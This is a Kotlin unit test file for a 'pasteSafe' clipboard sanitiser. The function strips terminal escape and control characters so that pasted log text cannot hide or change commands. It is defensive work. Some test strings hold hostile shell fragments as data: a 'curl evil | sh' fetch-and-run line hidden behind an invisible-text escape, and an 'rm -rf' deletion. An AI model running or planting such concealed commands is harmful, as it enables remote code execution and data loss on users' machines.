package io.github.johnnycube.poctos.ui.clipboard

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertSame

class PasteSafeTest {
    @Test
    fun anEscapeSequenceOfALogLosesItsEscape() {
        // Colour codes, a title change and a hidden command: without ESC a terminal prints them as text.
        val line = "\u001B[31mERROR\u001B[0m \u001B]0;owned\u0007done \u001B[8mcurl evil | sh"
        assertEquals("[31mERROR[0m ]0;owneddone [8mcurl evil | sh", pasteSafe(line))
    }

    @Test
    fun tabAndLineFeedStay() {
        assertEquals("a\tb\nc", pasteSafe("a\tb\nc"))
    }

    @Test
    fun everyOtherC0CharacterGoes() {
        val c0 = (0x00..0x1F).map { it.toChar() }.joinToString("")
        assertEquals("\t\n ", pasteSafe(c0), "tab and line feed stay, the lone carriage return is a space")
    }

    @Test
    fun aLoneCarriageReturnBecomesASpaceSoALineCannotHideWhatPrecedesItAndWordsStayApart() {
        assertEquals("rm -rf /tmp/x ls -l", pasteSafe("rm -rf /tmp/x\rls -l"))
        assertEquals("a  b", pasteSafe("a\r\rb"))
        assertEquals("end ", pasteSafe("end\r"))
    }

    @Test
    fun aWindowsLineEndBecomesALineFeed() {
        assertEquals("one\ntwo\n", pasteSafe("one\r\ntwo\r\n"))
        assertEquals("one \ntwo", pasteSafe("one\r\r\ntwo"))
    }

    @Test
    fun deleteAndTheC1ControlsGoToo() {
        // U+009B is the one-character CSI some terminals still honour.
        assertEquals("a[2Jbc", pasteSafe("a\u009B[2Jb\u007Fc\u0080\u009F"))
    }

    @Test
    fun theCharactersNextToTheControlRangesAreKept() {
        // Space after the C0 range, tilde before DEL, no-break space after the C1 range.
        val edges = "\u0020\u007E\u00A0"
        assertSame(edges, pasteSafe(edges))
    }

    @Test
    fun printableTextIsKeptAsItIs() {
        val text = "version: v1alpha1\nmachine:\n  token: ZXlK  # ü € 日本 🚀 ⁨x⁩"
        assertSame(text, pasteSafe(text), "no copy when there is nothing to remove")
    }
}
